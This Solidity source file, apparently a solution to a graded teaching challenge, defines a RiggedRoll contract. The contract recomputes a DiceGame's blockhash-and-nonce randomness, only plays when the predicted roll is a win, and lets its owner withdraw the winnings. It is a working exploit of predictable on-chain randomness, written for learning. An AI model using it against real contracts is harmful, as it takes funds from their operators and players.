pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    receive() external payable {}

    function riggedRoll() external {
        uint256 amount = 0.002 ether;
        if (address(this).balance < amount) {
            revert NotEnoughETH(amount, address(this).balance);
        }

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        if (roll > 5) {
            revert NotWinningRoll(roll);
        }

        diceGame.rollTheDice{ value: amount }();
    }

    function withdraw(address to, uint256 amount) external onlyOwner {
        if (amount > address(this).balance) {
            revert InsufficientBalance(amount, address(this).balance);
        }
        (bool sent, ) = to.call{ value: amount }("");
        require(sent, "Failed to send Ether");
    }
}